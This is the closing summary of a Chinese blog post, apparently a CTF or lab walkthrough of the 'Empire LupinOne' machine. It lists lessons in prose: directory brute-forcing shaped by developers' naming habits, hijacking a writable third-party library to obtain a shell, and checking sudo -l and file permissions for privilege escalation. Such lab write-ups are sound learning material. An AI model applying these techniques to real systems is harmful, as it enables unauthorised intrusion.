考察目录爆破技巧，可以模仿开发者或者实施者的开发习惯来进行模糊测试已到达更好的目录爆破，如果有权限，可以考虑劫持第三方库，即往第三方库写入拿到shell的代码。时刻关注权限（sudo -l），更具文件的权限来查找提权的办法。

[Empire LupinOne](https://grrchmy.cn/2026/08/03/empire-lupinone/)
<https://grrchmy.cn/2026/08/03/empire-lupinone/>

作者
:   清屿

发布于
:   2026年8月3日

更新于
:   2026年8月3日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
